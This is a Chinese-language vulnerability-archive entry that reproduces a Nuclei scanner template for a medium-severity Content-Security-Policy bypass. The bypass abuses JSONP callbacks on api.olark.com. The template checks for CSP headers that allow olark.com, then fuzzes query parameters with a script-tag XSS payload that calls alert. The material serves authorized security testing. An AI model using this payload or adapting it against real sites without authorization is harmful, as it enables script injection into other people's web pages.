---
title: 'olark-api-csp-bypass: Content-Security-Policy Bypass - Olark API'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Olark API
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/olark-api-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/tljKaqhceodnhCNPyjExsNYCC5djjLNvrPLlCwD2Yxa8kCpZRu8SjVKHGEsSoNwAVlUswjkpbcEXKY3dp_5QtciYq5Y63_S3SpC1W3e1CdoR1Ys
references:
- https://www.olark.com/help/csp-support
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://cspbypass.com/
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://blog.voorivex.team/a-weird-csp-bypass-led-to-35k-bounty
- https://www.cobalt.io/blog/csp-and-bypasses
---

# olark-api-csp-bypass: Content-Security-Policy Bypass - Olark API

> 数据来源：[BiuPoC](https://poc.biu.life/ti/tljKaqhceodnhCNPyjExsNYCC5djjLNvrPLlCwD2Yxa8kCpZRu8SjVKHGEsSoNwAVlUswjkpbcEXKY3dp_5QtciYq5Y63_S3SpC1W3e1CdoR1Ys) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Olark API
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: olark-api-csp-bypass

info:
  name: Content-Security-Policy Bypass - Olark API
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,olark-api,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "olark.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: olark_api_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://api.olark.com/2.0/visitors/z1nRAdDubyUjGyih018BZ0P04rBy00W3?_callback=alert&_method=PUT"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "olark_api_csp_xss == true"
# digest: 4b0a00483046022100f3402fa3a0214d95dc0c2721283d90a332a13b72d09f96c9446c0124520c6b7d02210091d168fae327c1f235dfd46e51232a0b383025723369750cfabcf8c4108593d7:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_olark-api-csp-bypass-content-security-policy-bypass-olark-api.yaml`](../../pocs/2025/2025_olark-api-csp-bypass-content-security-policy-bypass-olark-api.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/olark-api-csp-bypass.yaml
- https://www.olark.com/help/csp-support
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://cspbypass.com/
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://blog.voorivex.team/a-weird-csp-bypass-led-to-35k-bounty
- https://www.cobalt.io/blog/csp-and-bypasses
